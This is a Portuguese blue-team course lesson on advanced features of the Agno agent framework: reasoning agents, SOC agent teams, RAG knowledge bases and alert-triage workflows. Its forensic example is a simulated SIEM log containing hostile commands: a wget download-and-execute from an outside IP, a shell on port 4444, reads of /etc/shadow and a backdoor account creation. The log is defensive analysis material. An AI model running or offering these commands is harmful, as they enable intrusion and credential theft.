# 🛡️ Agentes de IA para Blue Teams — Dia 5: Agno Avançado

> **Duração estimada:** ~1 hora  
> **Pré-requisito:** Dias 1 a 5 concluídos  
> **Objetivo:** Explorar os recursos avançados do Agno (reasoning, teams, knowledge e workflows

---

## 📋 O que vamos fazer hoje

1. Reasoning — agentes que pensam antes de responder
2. Teams — múltiplos agentes colaborando
3. Knowledge — base de conhecimento interna
4. Workflows — pipelines determinísticos com IA


---

## 1. Reasoning — Raciocínio Explícito

### O que é?

Quando ativamos `reasoning`, o agente executa um ciclo interno de **pensar antes de agir**. Ele decompõe o problema, considera hipóteses e só então gera a resposta — similar ao modo thinking que vimos com os modelos `o3/o4-mini`, mas disponível para qualquer modelo.

**Benefícios em segurança:**
- Respostas muito mais precisas em incidentes complexos
- Menos "pulos" para conclusões erradas
- Raciocínio auditável — você vê o processo de pensamento

```python
# exemplos/aula05/reasoning_agent.py
from dotenv import load_dotenv
from agno.agent import Agent
from agno.models.openai import OpenAIChat

load_dotenv()

# O reasoning é ativado pelo parâmetro reasoning=True do próprio Agent —
# não existe classe separada a importar.
agente = Agent(
    name="Analista Forense",
    model=OpenAIChat(id="gpt-5.6"),
    description="Analista forense digital especializado em resposta a incidentes.",
    instructions=[
        "Analise cada evidência individualmente antes de correlacionar",
        "Considere hipóteses alternativas antes de concluir",
        "Indique o nível de confiança da sua análise: ALTO | MÉDIO | BAIXO",
    ],
    reasoning=True,      # Ativa raciocínio passo a passo
    markdown=True,
)

# Cenário complexo que se beneficia de raciocínio profundo
cenario = """
Eventos detectados no SIEM — Servidor web prod-01 (192.168.10.5):

03:14:22 - SSH login bem-sucedido: root de 185.220.101.45 (RU)
03:14:58 - Comando: wget http://185.220.101.45/update.sh -O /tmp/.update
03:15:01 - Comando: chmod +x /tmp/.update && /tmp/.update
03:15:03 - Novo processo: /tmp/.update (PID 9821)
03:15:04 - Conexão TCP de saída: 185.220.101.45:4444 (persistente)
03:15:31 - Leitura: /etc/shadow, /etc/passwd
03:16:44 - Comando: useradd -m -s /bin/bash svc_monitor
03:17:02 - Comando: echo 'svc_monitor:P@ssw0rd123' | chpasswd
03:17:45 - Varredura interna: 192.168.10.0/24 porta 22 (de prod-01)
03:18:12 - SSH login bem-sucedido: svc_monitor de 192.168.10.5 → prod-db (192.168.10.15)

Contexto: prod-01 é servidor web público. prod-db contém dados de clientes.
prod-db não deveria ter comunicação SSH com prod-01.
"""

agente.print_response(
    f"Analise esta sequência de eventos e determine:\n"
    f"1. O que aconteceu (timeline da intrusão)?\n"
    f"2. Qual é o nível de comprometimento atual?\n"
    f"3. Quais ações imediatas devem ser tomadas?\n\n{cenario}",
    stream=True,
)
```

---

## 2. Teams — Múltiplos Agentes Colaborando

### Por que Times de Agentes?

Um único agente generalista é bom. Mas para tarefas complexas, é mais eficaz ter **agentes especializados** colaborando — como uma equipe real de SOC.

**Modelos de colaboração no Agno:**

| Modo | Como funciona | Quando usar |
|------|--------------|-------------|
| `route` | Líder direciona para o especialista certo | Triagem de diferentes tipos de incidente |
| `collaborate` | Agentes discutem e chegam a consenso | Análises que precisam de múltiplas perspectivas |
| `coordinate` | Agentes executam em paralelo, líder consolida | Investigações com múltiplas fontes simultâneas |

---

### Exemplo: Time de Resposta a Incidentes

```python
# exemplos/aula05/team_soc.py
from dotenv import load_dotenv
from agno.agent import Agent
from agno.models.openai import OpenAIChat
from agno.team import Team, TeamMode
from agno.tools.websearch import WebSearchTools

load_dotenv()

# ── Agente 1: Especialista em Network ────────────────────────────
analista_network = Agent(
    name="Network Analyst",
    model=OpenAIChat(id="gpt-4o-mini"),
    description="Especialista em análise de tráfego de rede e IOCs de IP/domínio.",
    instructions=[
        "Analise IPs, domínios e padrões de tráfego",
        "Identifique técnicas MITRE ATT&CK relacionadas à rede",
        "Foque em: lateral movement, C2, exfiltração",
    ],
    tools=[WebSearchTools()],
    markdown=True,
)

# ── Agente 2: Especialista em Endpoint ───────────────────────────
analista_endpoint = Agent(
    name="Endpoint Analyst",
    model=OpenAIChat(id="gpt-4o-mini"),
    description="Especialista em análise de endpoints, processos e artefatos de malware.",
    instructions=[
        "Analise processos, arquivos, registry e persistence mechanisms",
        "Identifique técnicas MITRE ATT&CK relacionadas ao endpoint",
        "Foque em: execution, persistence, privilege escalation",
    ],
    markdown=True,
)

# ── Agente 3: Especialista em Threat Intelligence ─────────────────
analista_ti = Agent(
    name="Threat Intel Analyst",
    model=OpenAIChat(id="gpt-4o-mini"),
    description="Especialista em Threat Intelligence e atribuição de ataques.",
    instructions=[
        "Correlacione IOCs com grupos de ameaça conhecidos",
        "Identifique TTPs e padrões de ataque",
        "Pesquise em fontes públicas de inteligência",
    ],
    tools=[WebSearchTools()],
    markdown=True,
)

# ── Líder: Incident Commander ──────────────────────────────────────
incident_commander = Team(
    name="SOC Incident Response Team",
    mode=TeamMode.coordinate,     # Coordena todos em paralelo e consolida
    model=OpenAIChat(id="gpt-4o"),  # Modelo mais capaz para o líder
    members=[analista_network, analista_endpoint, analista_ti],
    description="Time de resposta a incidentes que coordena múltiplos especialistas.",
    instructions=[
        "Distribua a investigação entre os especialistas conforme suas áreas",
        "Consolide as análises em um relatório unificado",
        "Priorize ações de contenção imediata",
        "Produza um relatório final estruturado com: Sumário Executivo, "
        "Timeline, Análise Técnica, Atribuição e Plano de Remediação",
    ],
    markdown=True,
)

# Incidente a ser investigado
incident_commander.print_response(
    "Temos um incidente em andamento. "
    "IP 185.220.101.45 (Tor exit node) fez login SSH como root no prod-01. "
    "Detectamos execução de script malicioso, criação de backdoor e "
    "movimentação lateral para o banco de dados. "
    "Investiguem em paralelo e me deem um relatório completo.",
    stream=True,
)
```

---

## 3. Knowledge — Base de Conhecimento Interna

### O que é Knowledge?

Knowledge permite que o agente tenha acesso a uma **base de conhecimento própria** — documentos, runbooks, políticas, playbooks — que ele consulta automaticamente via RAG (Retrieval Augmented Generation).

**Aplicações em segurança:**
- Playbooks de resposta a incidentes da empresa
- Políticas de segurança internas
- Documentação de infraestrutura
- CVEs e advisories relevantes
- IOCs históricos

```bash
# Instalar dependência para knowledge (vector store local)
uv add lancedb tantivy
```

```python
# exemplos/aula05/agente_com_knowledge.py
from dotenv import load_dotenv
from agno.agent import Agent
from agno.models.openai import OpenAIChat
from agno.knowledge.knowledge import Knowledge
from agno.vectordb.lancedb import LanceDb
from agno.knowledge.embedder.openai import OpenAIEmbedder

load_dotenv()

# ── Criando a base de conhecimento ───────────────────────────────────
knowledge_base = Knowledge(
    vector_db=LanceDb(
        table_name="soc_knowledge",
        uri="tmp/lancedb",
        embedder=OpenAIEmbedder(id="text-embedding-3-small"),
    ),
)

# Carrega os documentos na primeira execução
# (nas próximas, skip_if_exists=True evita reprocessar)
knowledge_base.insert(
    name="SOC Documents",
    path="knowledge/",       # Pasta com seus documentos
    skip_if_exists=True,
)

# ── Agente que usa a knowledge base ──────────────────────────────────
agente = Agent(
    name="SOC Assistant",
    model=OpenAIChat(id="gpt-4o-mini"),
    knowledge=knowledge_base,
    description="""Assistente do SOC com acesso aos playbooks e políticas da empresa.
    Sempre consulte a base de conhecimento antes de responder.""",
    instructions=[
        "Consulte sempre os playbooks internos quando disponíveis",
        "Cite o documento fonte quando usar informações da knowledge base",
        "Se não encontrar na knowledge base, indique que está usando conhecimento geral",
    ],
    search_knowledge=True,   # Permite ao agente buscar na knowledge base
    markdown=True,
)
```

> 💡 **API de Knowledge no Agno 2.x:** use a classe genérica **`Knowledge`** (de `agno.knowledge.knowledge`) — as classes antigas por tipo (`TextKnowledgeBase`, `PDFKnowledgeBase`, etc.) foram unificadas. O embedder vem de **`agno.knowledge.embedder.openai`** (não mais `agno.embedder.openai`). Os documentos entram com **`.insert(name=..., path=..., skip_if_exists=True)`** — o antigo `.load(recreate=...)` não existe mais.

```python
agente.print_response(
    "Nosso playbook de ransomware diz para isolar o sistema imediatamente? "
    "Qual o procedimento completo?",
    stream=True,
)
```

**Estrutura da pasta `knowledge/`:**

```
knowledge/
├── playbook-ransomware.md
├── playbook-phishing.md
├── playbook-data-exfiltration.md
├── politica-resposta-incidentes.pdf
├── arquitetura-infraestrutura.md
└── iocs-historicos.txt
```

**Exemplo de conteúdo de playbook:**

```markdown
# knowledge/playbook-ransomware.md

## Playbook: Resposta a Ransomware
**Versão:** 2.1 | **Última atualização:** Jan 2025

### Fase 1 — Identificação (0-15 min)
1. Confirmar criptografia de arquivos via extensão anômala
2. Verificar nota de resgate (geralmente README.txt ou similar)
3. Identificar vetor de entrada via logs de autenticação
4. Identificar Patient Zero (primeiro sistema afetado)

### Fase 2 — Contenção (15-30 min)
1. **ISOLAR IMEDIATAMENTE** o(s) sistema(s) afetado(s) da rede
   - Desconectar cabo de rede OU desabilitar NIC via IPMI
   - NÃO desligar o sistema (preserva evidências em memória)
2. Bloquear comunicação com domínios/IPs do C2 no firewall
3. Suspender contas comprometidas no AD
4. Notificar: CISO, Jurídico, Comunicação

### Fase 3 — Erradicação
...
```

---

## 4. Workflows — Pipelines com IA

### O que é um Workflow?

Um Workflow no Agno é uma sequência **determinística** de etapas, onde cada etapa pode usar IA. Diferente de um agente que decide o que fazer, um workflow segue um caminho predefinido — com IA dentro de cada passo.

**Quando usar workflow vs agente:**

| | Agente | Workflow |
|-|--------|---------|
| **Fluxo** | Decide dinamicamente | Predefinido e controlado |
| **Previsibilidade** | Menor | Alta |
| **Auditoria** | Mais difícil | Fácil |
| **Quando usar** | Investigações abertas | Processos padronizados |

**Exemplo em segurança:** Um workflow de triagem de alertas sempre executa os mesmos passos, na mesma ordem, para cada alerta.

No Agno 2.x, um `Workflow` é montado a partir de uma lista de **`Step`**, e cada step tem um **`executor`** — uma função que recebe um `StepInput` e devolve um `StepOutput`. Não existe mais a subclasse de `Workflow` com `run()` gerador nem os objetos `RunResponse`/`RunEvent` da v1.

```python
# exemplos/aula05/workflow_triagem.py
from pathlib import Path
from dotenv import load_dotenv
from agno.agent import Agent
from agno.db.sqlite import SqliteDb
from agno.models.openai import OpenAIChat
from agno.workflow import Workflow
from agno.workflow.step import Step
from agno.workflow.types import StepInput, StepOutput

load_dotenv()
Path("tmp").mkdir(parents=True, exist_ok=True)

# ── Agentes especializados para cada etapa ────────────────────────
classificador = Agent(
    name="Classificador",
    model=OpenAIChat(id="gpt-4o-mini"),
    instructions=[
        "Classifique o alerta em: tipo, severidade (CRÍTICO/ALTO/MÉDIO/BAIXO) e se é provável falso positivo",
        "Responda somente em JSON válido com: tipo, severidade, falso_positivo, confianca",
    ],
)

enriquecedor = Agent(
    name="Enriquecedor",
    model=OpenAIChat(id="gpt-4o-mini"),
    instructions=[
        "Adicione contexto ao alerta: técnicas MITRE ATT&CK, TTPs, possível impacto",
        "Considere a classificação recebida na análise",
    ],
)

gerador_ticket = Agent(
    name="Gerador de Ticket",
    model=OpenAIChat(id="gpt-4o-mini"),
    instructions=[
        "Gere um ticket estruturado: título, descrição, ações imediatas, responsável sugerido",
        "Use linguagem clara para analistas L1 e L2",
    ],
)

# ── Executores das etapas ─────────────────────────────────────────
def executar_classificacao(step_input: StepInput) -> StepOutput:
    alerta = str(step_input.input or "").strip()
    if not alerta:
        return StepOutput(content="Nenhum alerta foi fornecido.", success=False, stop=True)
    resposta = classificador.run(f"Classifique este alerta:\n{alerta}", stream=False)
    return StepOutput(content=str(resposta.content))

def executar_enriquecimento(step_input: StepInput) -> StepOutput:
    alerta = str(step_input.input or "")
    classificacao = step_input.get_step_content("classificacao")
    resposta = enriquecedor.run(
        f"Alerta original:\n{alerta}\n\nClassificação:\n{classificacao}\n\n"
        f"Adicione contexto de threat intelligence e técnicas MITRE ATT&CK.",
        stream=False,
    )
    return StepOutput(content=str(resposta.content))

def executar_geracao_ticket(step_input: StepInput) -> StepOutput:
    alerta = str(step_input.input or "")
    classificacao = step_input.get_step_content("classificacao")
    enriquecimento = step_input.get_step_content("enriquecimento")
    resposta = gerador_ticket.run(
        f"Gere o ticket de incidente com base na análise:\n\n"
        f"Alerta: {alerta}\nClassificação: {classificacao}\nContexto: {enriquecimento}",
        stream=False,
    )
    return StepOutput(content=str(resposta.content))

# ── Workflow: lista de Steps ──────────────────────────────────────
workflow = Workflow(
    name="Triagem de Alertas de Segurança",
    description="Pipeline de classificação, enriquecimento e geração de ticket",
    db=SqliteDb(session_table="triagem_workflow", db_file="tmp/workflows.db"),
    steps=[
        Step(name="classificacao", executor=executar_classificacao),
        Step(name="enriquecimento", executor=executar_enriquecimento),
        Step(name="geracao_ticket", executor=executar_geracao_ticket),
    ],
)

alerta_exemplo = """
ALERTA SIEM - ID: SEC-2025-0847
Timestamp: 2025-03-15 03:14:22 UTC
Severidade detectada: HIGH
Evento: SSH_LOGIN_ROOT_EXTERNAL
Host: prod-web-01 (192.168.10.5)
IP Origem: 185.220.101.45 (AS: Tor Project, País: RU)
Usuário: root
Método auth: password
Tentativas anteriores: 47 (últimos 5 min)
"""

if __name__ == "__main__":
    workflow.print_response(
        input=alerta_exemplo, stream=True, stream_events=True, markdown=True
    )
```

> 💡 **Como os steps trocam dados:** cada `Step` recebe um `StepInput`. `step_input.input` é a entrada original do workflow; `step_input.get_step_content("nome_do_step")` recupera a saída de um step anterior pelo nome. O executor sempre devolve um `StepOutput` (com `content`, e opcionalmente `success`/`stop` para interromper o pipeline).

---

## ✅ Checklist do Dia 5

- [ ] Testou reasoning e viu o raciocínio passo a passo
- [ ] Criou um Team com pelo menos 2 agentes especializados
- [ ] Entendeu a diferença entre Team e Workflow
- [ ] Criou (ou entendeu) uma knowledge base com documentos da empresa
- [ ] Consegue ver tool calls e histórico na interface visual

---

## 📚 Referências

- [Agno — Reasoning](https://docs.agno.com/reasoning/overview)
- [Agno — Teams](https://docs.agno.com/teams/overview)
- [Agno — Knowledge](https://docs.agno.com/knowledge/overview)
- [Agno — Workflows](https://docs.agno.com/workflows/overview)

---

> **Próxima aula (Dia 6):** Interfaces — AgentOS, AgentUI e Gradio. Servindo seus agentes com FastAPI — do zero ao endpoint REST, streaming, autenticação básica e deploy de um sistema completo.
